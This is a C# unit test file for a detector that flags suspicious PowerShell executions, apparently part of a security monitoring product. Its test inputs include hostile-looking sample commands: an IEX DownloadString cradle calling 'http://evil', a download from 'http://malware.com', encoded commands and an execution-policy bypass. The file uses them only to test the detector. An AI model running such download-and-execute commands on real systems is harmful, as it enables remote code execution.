using Detection.Application.Detectors;
using Detection.Domain.Context;
using Detection.Domain.Interfaces;
using Detection.Domain.ValueObjects;
using NSubstitute;

namespace SentinelAI.Tests.Unit.Detection;

public sealed class SuspiciousPowerShellDetectorTests
{
    private readonly IWindowStateStore          _store    = Substitute.For<IWindowStateStore>();
    private readonly SuspiciousPowerShellDetector _detector = new();

    private static EvaluatableEvent PowerShell(string rawJson) =>
        new(Guid.NewGuid(), "powershell_execution", DateTimeOffset.UtcNow, 60,
            null, null, null, null, null, rawJson);

    [Fact]
    public void CanEvaluate_PowerShellExecution_ReturnsTrue()
    {
        _detector.CanEvaluate(PowerShell("{}")).Should().BeTrue();
    }

    [Fact]
    public void CanEvaluate_OtherEventType_ReturnsFalse()
    {
        var evt = new EvaluatableEvent(Guid.NewGuid(), "auth_failure",
            DateTimeOffset.UtcNow, 50, null, null, null, null, null, "{}");
        _detector.CanEvaluate(evt).Should().BeFalse();
    }

    [Theory]
    [InlineData("""{"cmd":"-EncodedCommand dGVzdA=="}""")]
    [InlineData("""{"cmd":"IEX(New-Object Net.WebClient).DownloadString('http://evil')"}""")]
    [InlineData("""{"cmd":"Invoke-Expression $x"}""")]
    [InlineData("""{"cmd":"DownloadString('http://malware.com')"}""")]
    [InlineData("""{"cmd":"-ExecutionPolicy Bypass -File script.ps1"}""")]
    [InlineData("""{"cmd":"[Convert]::FromBase64String('abc')"}""")]
    [InlineData("""{"cmd":"New-Object Net.WebClient"}""")]
    public async Task SuspiciousPattern_ReturnsDetectionResult(string rawJson)
    {
        var result = await _detector.EvaluateAsync(
            PowerShell(rawJson), new DetectionContext(_store), default);

        result.Should().NotBeNull();
        result!.RuleName.Should().Be("Suspicious PowerShell");
        result.MitreTechniques.Should().Contain("T1059.001");
        result.Severity.Should().Be(75);
    }

    [Fact]
    public async Task CleanCommand_ReturnsNull()
    {
        var result = await _detector.EvaluateAsync(
            PowerShell("""{"cmd":"Get-Process"}"""), new DetectionContext(_store), default);

        result.Should().BeNull();
    }
}
